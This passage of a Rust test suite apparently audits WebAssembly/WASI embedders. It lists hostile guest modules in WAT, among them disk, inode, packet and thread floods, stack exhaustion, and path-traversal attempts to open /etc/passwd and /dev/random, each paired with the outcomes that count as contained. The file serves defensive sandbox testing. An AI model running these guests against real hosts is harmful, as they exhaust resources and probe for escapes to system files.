                 (import "wasi_snapshot_preview1" "fd_pwrite"
                   (func $pwrite (param i32 i32 i32 i64 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_pread"
                   (func $pread (param i32 i32 i32 i64 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "read")
                 (func (export "_start") (local $fd i32)
                   (i32.store (i32.const 0) (i32.const 1024))
                   (i32.store (i32.const 4) (i32.const 4096))
                   ;; oflags CREAT; rights fd_read | fd_write
                   (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 4)
                         (i32.const 1) (i64.const 66) (i64.const 0) (i32.const 0) (i32.const 8))
                     (then (call $exit (i32.const 0))))
                   (local.set $fd (i32.load (i32.const 8)))
                   (if (call $pwrite (local.get $fd) (i32.const 0) (i32.const 1) (i64.const 0)
                         (i32.const 12))
                     (then (call $exit (i32.const 0))))
                   (i32.store (i32.const 4) (i32.const 1))
                   (loop $again
                     (drop (call $pread (local.get $fd) (i32.const 0) (i32.const 1) (i64.const 0)
                       (i32.const 12)))
                     (br $again))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::FuelExhausted), V(K::Timeout)],
    },
    HostileGuest {
        id: "small-write-flood",
        threat: "Yu et al. 2025, sec. 5.2 (write, small chunks): writes one byte at offset 0 \
                 forever; each call costs host CPU and file-system work",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_pwrite"
                   (func $pwrite (param i32 i32 i32 i64 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "small")
                 (func (export "_start") (local $fd i32)
                   (i32.store (i32.const 0) (i32.const 1024))
                   (i32.store (i32.const 4) (i32.const 1))
                   ;; oflags CREAT; rights fd_read | fd_write
                   (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 5)
                         (i32.const 1) (i64.const 66) (i64.const 0) (i32.const 0) (i32.const 8))
                     (then (call $exit (i32.const 0))))
                   (local.set $fd (i32.load (i32.const 8)))
                   (loop $again
                     (if (call $pwrite (local.get $fd) (i32.const 0) (i32.const 1) (i64.const 0)
                           (i32.const 12))
                       (then (call $exit (i32.const 0))))
                     (br $again))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::FuelExhausted), V(K::Timeout)],
    },
    HostileGuest {
        id: "device-read",
        threat: "Yu et al. 2025, sec. 5.2-5.3: reads /dev/random to drain the host's entropy \
                 pool; fails if any of /dev/random, ../dev/random (up to 8 levels) or \
                 dev/random opens through the preopen",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 64) "/dev/random")
                 (data (i32.const 96) "dev/random")
                 (data (i32.const 128) "../../../../../../../../dev/random")
                 (func $try (param $p i32) (param $n i32)
                   ;; rights fd_read; open read-only
                   (if (i32.eqz (call $open (i32.const 3) (i32.const 1) (local.get $p) (local.get $n)
                         (i32.const 0) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8)))
                     (then (call $exit (i32.const 1)))))
                 (func (export "_start") (local $up i32)
                   (call $try (i32.const 64) (i32.const 11))
                   (call $try (i32.const 96) (i32.const 10))
                   ;; ../dev/random, ../../dev/random, ... ../../../../../../../../dev/random
                   (local.set $up (i32.const 1))
                   (loop $deeper
                     (call $try
                       (i32.sub (i32.const 152) (i32.mul (local.get $up) (i32.const 3)))
                       (i32.add (i32.const 10) (i32.mul (local.get $up) (i32.const 3))))
                     (local.set $up (i32.add (local.get $up) (i32.const 1)))
                     (br_if $deeper (i32.le_u (local.get $up) (i32.const 8))))
                   (call $exit (i32.const 0))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "packet-flood",
        threat: "Yu et al. 2025, sec. 5.3: floods packets with sock_send; tries every \
                 descriptor from 3 to 63 and sends forever on any that accepts",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "sock_send"
                   (func $send (param i32 i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start") (local $fd i32)
                   (i32.store (i32.const 0) (i32.const 1024))
                   (i32.store (i32.const 4) (i32.const 1400))
                   (local.set $fd (i32.const 3))
                   (loop $next
                     (if (i32.eqz (call $send (local.get $fd) (i32.const 0) (i32.const 1)
                           (i32.const 0) (i32.const 12)))
                       (then
                         (loop $flood
                           (drop (call $send (local.get $fd) (i32.const 0) (i32.const 1)
                             (i32.const 0) (i32.const 12)))
                           (br $flood))))
                     (local.set $fd (i32.add (local.get $fd) (i32.const 1)))
                     (br_if $next (i32.lt_u (local.get $fd) (i32.const 64))))
                   (call $exit (i32.const 0))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::FuelExhausted), V(K::Timeout)],
    },
    HostileGuest {
        id: "sync-flood",
        threat: "Yu et al. 2025, sec. 5.2: rewrites 4 KiB at offset 0 and calls fd_datasync and \
                 fd_sync forever; each sync costs host disk I/O and CPU the guest is not charged for",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_pwrite"
                   (func $pwrite (param i32 i32 i32 i64 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_datasync" (func $datasync (param i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_sync" (func $sync (param i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "sync")
                 (func (export "_start") (local $fd i32)
                   (i32.store (i32.const 0) (i32.const 1024))
                   (i32.store (i32.const 4) (i32.const 4096))
                   ;; oflags CREAT; rights fd_datasync | fd_read | fd_sync | fd_write
                   (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 4)
                         (i32.const 1) (i64.const 83) (i64.const 0) (i32.const 0) (i32.const 8))
                     (then (call $exit (i32.const 0))))
                   (local.set $fd (i32.load (i32.const 8)))
                   (loop $again
                     (drop (call $pwrite (local.get $fd) (i32.const 0) (i32.const 1) (i64.const 0)
                       (i32.const 12)))
                     (drop (call $datasync (local.get $fd)))
                     (drop (call $sync (local.get $fd)))
                     (br $again))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::FuelExhausted), V(K::Timeout)],
    },
    HostileGuest {
        id: "file-churn",
        threat: "Yu et al. 2025, sec. 5.2: creates, closes and unlinks one file forever; each \
                 round costs host file-system work the guest is not charged for",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_close" (func $close (param i32) (result i32)))
                 (import "wasi_snapshot_preview1" "path_unlink_file"
                   (func $unlink (param i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "churn")
                 (func (export "_start")
                   (loop $again
                     ;; oflags CREAT | TRUNC; rights fd_read | fd_write
                     (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 5)
                           (i32.const 9) (i64.const 66) (i64.const 0) (i32.const 0) (i32.const 8))
                       (then (call $exit (i32.const 0))))
                     (drop (call $close (i32.load (i32.const 8))))
                     (drop (call $unlink (i32.const 3) (i32.const 16) (i32.const 5)))
                     (br $again))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::FuelExhausted), V(K::Timeout)],
    },
    HostileGuest {
        id: "inode-flood",
        threat: "Yu et al. 2025, sec. 4.2: creates empty files i000000, i000001, ... and never \
                 removes them; fails if 100,000 are created, which outlive the run",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_close" (func $close (param i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "i000000")
                 (func $name (param $n i32) (local $i i32)
                   ;; writes $n as six decimal digits at 17..22
                   (local.set $i (i32.const 22))
                   (loop $digit
                     (i32.store8 (local.get $i)
                       (i32.add (i32.const 48) (i32.rem_u (local.get $n) (i32.const 10))))
                     (local.set $n (i32.div_u (local.get $n) (i32.const 10)))
                     (local.set $i (i32.sub (local.get $i) (i32.const 1)))
                     (br_if $digit (i32.ge_u (local.get $i) (i32.const 17)))))
                 (func (export "_start") (local $n i32)
                   (loop $next
                     (call $name (local.get $n))
                     ;; oflags CREAT | EXCL; rights fd_read | fd_write
                     (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 7)
                           (i32.const 5) (i64.const 66) (i64.const 0) (i32.const 0) (i32.const 8))
                       (then (call $exit (i32.const 0))))
                     (drop (call $close (i32.load (i32.const 8))))
                     (local.set $n (i32.add (local.get $n) (i32.const 1)))
                     (br_if $next (i32.lt_u (local.get $n) (i32.const 100000))))
                   (call $exit (i32.const 1))))"#,
        ),
        uses_wasi: true,
        contained: &[
            Exit(0),
            V(K::ResourceLimit),
            Trap,
            V(K::FuelExhausted),
            V(K::Timeout),
        ],
    },
    HostileGuest {
        id: "disk-fill",
        threat: "Yu et al. 2025, sec. 5.2: appends 256 KiB chunks to one file; fails if 1 GiB is \
                 written, which outlives the run and is not charged to any memory limit",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "fd_write"
                   (func $write (param i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 5)
                 (data (i32.const 16) "fill")
                 (func (export "_start") (local $fd i32) (local $total i64)
                   (i32.store (i32.const 0) (i32.const 65536))
                   (i32.store (i32.const 4) (i32.const 262144))
                   ;; oflags CREAT | TRUNC; rights fd_read | fd_write
                   (if (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 4)
                         (i32.const 9) (i64.const 66) (i64.const 0) (i32.const 0) (i32.const 8))
                     (then (call $exit (i32.const 0))))
                   (local.set $fd (i32.load (i32.const 8)))
                   (loop $more
                     (if (i32.or
                           (call $write (local.get $fd) (i32.const 0) (i32.const 1) (i32.const 12))
                           (i32.eqz (i32.load (i32.const 12))))
                       (then (call $exit (i32.const 0))))
                     (local.set $total
                       (i64.add (local.get $total) (i64.extend_i32_u (i32.load (i32.const 12)))))
                     (br_if $more (i64.lt_u (local.get $total) (i64.const 1073741824))))
                   (call $exit (i32.const 1))))"#,
        ),
        uses_wasi: true,
        contained: &[
            Exit(0),
            V(K::HostcallTooLarge),
            V(K::MemoryLimit),
            Trap,
            V(K::FuelExhausted),
            V(K::Timeout),
        ],
    },
    HostileGuest {
        id: "thread-spawn-flood",
        threat: "Yu et al. 2025, sec. 4.4: spawns 1,000 wasi-threads that spin forever; fails if \
                 every spawn succeeds, multiplying the CPU one guest can take",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi" "thread-spawn" (func $spawn (param i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (import "env" "memory" (memory 1 1 shared))
                 (func (export "wasi_thread_start") (param i32 i32)
                   (loop $spin (br $spin)))
                 (func (export "_start") (local $n i32)
                   (loop $next
                     (if (i32.lt_s (call $spawn (local.get $n)) (i32.const 0))
                       (then (call $exit (i32.const 0))))
                     (local.set $n (i32.add (local.get $n) (i32.const 1)))
                     (br_if $next (i32.lt_u (local.get $n) (i32.const 1000))))
                   (call $exit (i32.const 1))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), Invalid, Trap, V(K::FuelExhausted), V(K::Timeout)],
    },
];

/// Every `assert_exhaustion` case of the WebAssembly spec test suite
/// (<https://github.com/WebAssembly/testsuite>, Apache-2.0): runaway direct,
/// mutual and indirect recursion, a recursive factorial of 2^30, and calls
/// to a function with more than a page of locals, which must not skip the
/// stack guard page. Written by the spec's authors, not for any embedder.
/// The spec requires each to end with "call stack exhausted"; a stack
/// overflow or a trap is contained.
///
/// The modules are the spec files' own, unmodified, with a `_start` export
/// added that makes one of the file's `assert_exhaustion` calls.
pub fn spec_guests() -> &'static [HostileGuest] {
    SPEC_GUESTS
}

const CALL: &str = include_str!("spec/call.wat");
const CALL_INDIRECT: &str = include_str!("spec/call_indirect.wat");
const FAC: &str = include_str!("spec/fac.wat");
const GUARD_PAGE: &str = include_str!("spec/skip_stack_guard_page.wat");

/// `module` with `(func (export "_start") body)` added.
fn with_start(module: &str, body: &str) -> Vec<u8> {
    let end = module.rfind(')').unwrap_or(module.len());
    let text = format!("{} (func (export \"_start\") {body}))", &module[..end]);
    wat::parse_str(&text).unwrap_or_else(|_| text.into_bytes())
}

macro_rules! spec_guest {
    ($id:literal, $file:literal, $module:expr, $call:literal) => {
        HostileGuest {
            id: $id,
            threat: concat!(
                "WebAssembly spec test suite, ",
                $file,
                ": assert_exhaustion of ",
                $call
            ),
            source: GuestSource::Generated(|| with_start($module, $call)),
            uses_wasi: false,
            contained: &[V(K::StackOverflow), Trap],
        }
    };
}

static SPEC_GUESTS: &[HostileGuest] = &[
    spec_guest!("spec-call-runaway", "call.wast", CALL, "(call $runaway)"),
    spec_guest!(
        "spec-call-mutual-runaway",
        "call.wast",
        CALL,
        "(call $mutual-runaway1)"
    ),
    spec_guest!(
        "spec-call-indirect-runaway",
        "call_indirect.wast",
        CALL_INDIRECT,
        "(call $runaway)"
    ),
    spec_guest!(
        "spec-call-indirect-mutual-runaway",
        "call_indirect.wast",
        CALL_INDIRECT,
        "(call $mutual-runaway1)"
    ),
    spec_guest!(
        "spec-fac-rec",
        "fac.wast",
        FAC,
        "(drop (call 0 (i64.const 1073741824)))"
    ),
    spec_guest!(
        "spec-guard-page-skip-0",
        "skip-stack-guard-page.wast",
        GUARD_PAGE,
        "(call $test-guard-page-skip (i32.const 0))"
    ),
    spec_guest!(
        "spec-guard-page-skip-900",
        "skip-stack-guard-page.wast",
        GUARD_PAGE,
        "(call $test-guard-page-skip (i32.const 900))"
    ),
];

static GUESTS: &[HostileGuest] = &[
    HostileGuest {
        id: "infinite-loop",
        threat: "burns CPU forever in guest code",
        source: GuestSource::Wat(r#"(module (func (export "_start") (loop (br 0))))"#),
        uses_wasi: false,
        contained: RUNAWAY,
    },
    HostileGuest {
        id: "start-section-loop",
        threat: "burns CPU during instantiation, before any export is called",
        source: GuestSource::Wat(
            r#"(module (func $f (loop (br 0))) (start $f) (func (export "_start")))"#,
        ),
        uses_wasi: false,
        contained: RUNAWAY,
    },
    HostileGuest {
        id: "deep-recursion",
        threat: "exhausts the native stack",
        source: GuestSource::Wat(r#"(module (func $f (export "_start") (call $f)))"#),
        uses_wasi: false,
        contained: &[V(K::StackOverflow)],
    },
    HostileGuest {
        id: "memory-grow-flood",
        threat: "grows linear memory until the host runs out",
        source: GuestSource::Wat(
            r#"(module (memory 1)
                 (func (export "_start")
                   (loop (drop (memory.grow (i32.const 16))) (br 0))))"#,
        ),
        uses_wasi: false,
        contained: &[V(K::MemoryLimit), V(K::FuelExhausted), V(K::Timeout)],
    },
    HostileGuest {
        id: "huge-initial-memory",
        threat: "declares ~1.9 GiB of initial memory",
        source: GuestSource::Wat(r#"(module (memory 30000) (func (export "_start")))"#),
        uses_wasi: false,
        contained: &[V(K::MemoryLimit)],
    },
    HostileGuest {
        id: "table-grow-flood",
        threat: "grows a table until the host runs out",
        source: GuestSource::Wat(
            r#"(module (table 1 funcref)
                 (func (export "_start")
                   (loop (drop (table.grow (ref.null func) (i32.const 1000))) (br 0))))"#,
        ),
        uses_wasi: false,
        contained: &[
            V(K::TableLimit),
            V(K::MemoryLimit),
            V(K::FuelExhausted),
            V(K::Timeout),
        ],
    },
    HostileGuest {
        id: "huge-initial-table",
        threat: "declares a 50M-element table",
        source: GuestSource::Wat(r#"(module (table 50000000 funcref) (func (export "_start")))"#),
        uses_wasi: false,
        contained: &[V(K::TableLimit), V(K::MemoryLimit)],
    },
    HostileGuest {
        id: "unreachable",
        threat: "traps deliberately; the host must survive",
        source: GuestSource::Wat(r#"(module (func (export "_start") unreachable))"#),
        uses_wasi: false,
        contained: &[Trap],
    },
    HostileGuest {
        id: "out-of-bounds-load",
        threat: "reads outside linear memory",
        source: GuestSource::Wat(
            r#"(module (memory 1)
                 (func (export "_start") (drop (i32.load (i32.const -16)))))"#,
        ),
        uses_wasi: false,
        contained: &[Trap],
    },
    HostileGuest {
        id: "undeclared-host-import",
        threat: "imports a host function nobody granted",
        source: GuestSource::Wat(
            r#"(module (import "env" "system" (func (param i32))) (func (export "_start")))"#,
        ),
        uses_wasi: false,
        contained: &[V(K::ImportDenied)],
    },
    HostileGuest {
        id: "memory-import",
        threat: "imports host memory instead of owning its own",
        source: GuestSource::Wat(
            r#"(module (import "env" "memory" (memory 1)) (func (export "_start")))"#,
        ),
        uses_wasi: false,
        contained: &[V(K::ImportDenied)],
    },
    HostileGuest {
        id: "legacy-wasi",
        threat: "uses the unmaintained wasi_unstable module",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_unstable" "proc_exit" (func (param i32)))
                 (func (export "_start")))"#,
        ),
        uses_wasi: true,
        contained: &[V(K::ImportDenied)],
    },
    HostileGuest {
        id: "malformed-module",
        threat: "feeds the compiler garbage bytes",
        source: GuestSource::Bytes(b"\0asm\x01\0\0\0\xff\xff\xff\xff"),
        uses_wasi: false,
        contained: &[Invalid],
    },
    HostileGuest {
        id: "oversized-module",
        threat: "valid module padded to 20 MiB to stall compilation",
        source: GuestSource::Generated(oversized_module),
        uses_wasi: false,
        contained: &[V(K::ModuleTooLarge)],
    },
    HostileGuest {
        id: "stdout-flood",
        threat: "writes to stdout forever so the host buffers it",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "fd_write"
                   (func $write (param i32 i32 i32 i32) (result i32)))
                 (memory (export "memory") 2)
                 (func (export "_start")
                   (i32.store (i32.const 0) (i32.const 64))
                   (i32.store (i32.const 4) (i32.const 65536))
                   (loop
                     (drop (call $write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8)))
                     (br 0))))"#,
        ),
        uses_wasi: true,
        contained: &[V(K::FuelExhausted), V(K::Timeout), Trap],
    },
    HostileGuest {
        id: "hostcall-huge-write",
        threat: "one 32 MiB fd_write; fails if the host accepts more than 16 MiB in one call (GHSA-852m-cvvp-9p4w)",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "fd_write"
                   (func $write (param i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 528)
                 (func (export "_start")
                   (i32.store (i32.const 0) (i32.const 16))
                   (i32.store (i32.const 4) (i32.const 33554432))
                   (call $exit
                     (i32.and
                       (i32.eqz (call $write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8)))
                       (i32.gt_u (i32.load (i32.const 8)) (i32.const 16777216))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "random-get-huge",
        threat: "asks the host to generate 32 MiB of random bytes at once (GHSA-852m-cvvp-9p4w)",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "random_get"
                   (func $rand (param i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 528)
                 (func (export "_start")
                   (call $exit (i32.eqz (call $rand (i32.const 0) (i32.const 33554432))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0), V(K::HostcallTooLarge), V(K::MemoryLimit), Trap],
    },
    HostileGuest {
        id: "fd-table-flood",
        threat: "opens handles without closing them; fails if more than 1000 are open at once (GHSA-852m-cvvp-9p4w)",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) ".")
                 (func (export "_start") (local $n i32)
                   (block $done
                     (loop $next
                       (br_if $done
                         (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 1)
                           (i32.const 2) (i64.const 0) (i64.const 0) (i32.const 0) (i32.const 8)))
                       (local.set $n (i32.add (local.get $n) (i32.const 1)))
                       (br_if $next (i32.le_u (local.get $n) (i32.const 1000)))))
                   (call $exit (i32.gt_u (local.get $n) (i32.const 1000)))))"#,
        ),
        uses_wasi: true,
        contained: &[
            Exit(0),
            V(K::ResourceLimit),
            Trap,
            V(K::FuelExhausted),
            V(K::Timeout),
        ],
    },
    HostileGuest {
        id: "path-escape",
        threat: "opens ../../../../../../etc/passwd relative to the first preopen",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "../../../../../../etc/passwd")
                 (func (export "_start")
                   (call $exit (i32.eqz
                     (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 28)
                       (i32.const 0) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "absolute-path",
        threat: "opens /etc/passwd through the first preopen",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "path_open"
                   (func $open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (data (i32.const 16) "/etc/passwd")
                 (func (export "_start")
                   (call $exit (i32.eqz
                     (call $open (i32.const 3) (i32.const 0) (i32.const 16) (i32.const 11)
                       (i32.const 0) (i64.const 2) (i64.const 0) (i32.const 0) (i32.const 8))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "socket-accept",
        threat: "tries to accept a network connection on fd 3",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "sock_accept"
                   (func $accept (param i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (call $exit (i32.eqz (call $accept (i32.const 3) (i32.const 0) (i32.const 8))))))"#,
        ),
        uses_wasi: true,
        contained: &[Exit(0)],
    },
    HostileGuest {
        id: "sleep-forever",
        threat: "blocks inside a host call (poll_oneoff, 1 hour) where fuel and epochs cannot reach",
        source: GuestSource::Wat(
            r#"(module
                 (import "wasi_snapshot_preview1" "poll_oneoff"
                   (func $poll (param i32 i32 i32 i32) (result i32)))
                 (import "wasi_snapshot_preview1" "proc_exit" (func $exit (param i32)))
                 (memory (export "memory") 1)
                 (func (export "_start")
                   (i32.store8 (i32.const 8) (i32.const 0))
                   (i32.store (i32.const 16) (i32.const 1))
                   (i64.store (i32.const 24) (i64.const 3600000000000))
                   (drop (call $poll (i32.const 0) (i32.const 64) (i32.const 1) (i32.const 128)))
                   (call $exit (i32.const 1))))"#,
        ),
        uses_wasi: true,
        contained: &[V(K::Timeout)],
    },
];

/// A valid module with an empty `_start` and a 20 MiB custom section.
fn oversized_module() -> Vec<u8> {
    const PAD: usize = 20 * 1024 * 1024;
    let mut m = b"\0asm\x01\0\0\0".to_vec();
    // Custom section: id 0, size, name "x", padding.
    m.push(0);
    leb128(&mut m, (PAD + 2) as u32);
    m.extend_from_slice(&[1, b'x']);
    m.resize(m.len() + PAD, 0);
    // type: () -> ()
    m.extend_from_slice(&[1, 4, 1, 0x60, 0, 0]);
    // func: one function of type 0
    m.extend_from_slice(&[3, 2, 1, 0]);
    // export "_start" func 0
    m.extend_from_slice(&[7, 10, 1, 6]);
    m.extend_from_slice(b"_start");
    m.extend_from_slice(&[0, 0]);
    // code: one empty body
    m.extend_from_slice(&[10, 4, 1, 2, 0, 0x0b]);
    m
}

fn leb128(out: &mut Vec<u8>, mut v: u32) {
    loop {
        let byte = (v & 0x7f) as u8;
        v >>= 7;
        if v == 0 {
            out.push(byte);
            return;
        }
        out.push(byte | 0x80);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ids_are_unique() {
        let mut ids: Vec<_> = guests()
            .iter()
            .chain(cve_guests())
            .chain(resource_guests())
            .chain(spec_guests())
            .map(|g| g.id)
            .collect();
        ids.sort_unstable();
        let n = ids.len();
        ids.dedup();
        assert_eq!(ids.len(), n);
    }

    /// Every guest except `malformed-module` is valid WebAssembly, so a rejection
    /// by an embedder is a policy decision, not a parse error.
    #[test]
    fn guests_are_valid_wasm() {
        for g in guests()
            .iter()
            .chain(cve_guests())
            .chain(resource_guests())
            .chain(spec_guests())
        {
            if let GuestSource::Wat(s) = g.source {
                wat::parse_str(s).unwrap_or_else(|e| panic!("{}: {e}", g.id));
            }
            let valid = wasmparser::validate(&g.bytes()).is_ok();
            assert_eq!(valid, g.id != "malformed-module", "{}", g.id);
        }
    }

    #[test]
    fn import_denial_is_always_contained() {
        let g = &guests()[0];
        assert!(g.is_contained(&Observed::Violation(Stop::ImportDenied)));
        assert!(!g.is_contained(&Observed::Exit(0)));
    }

    #[test]
    fn panicking_embedder_fails() {
        let report = audit_with(Duration::from_secs(5), |_| panic!("boom"));
        assert!(!report.passed());
    }
}
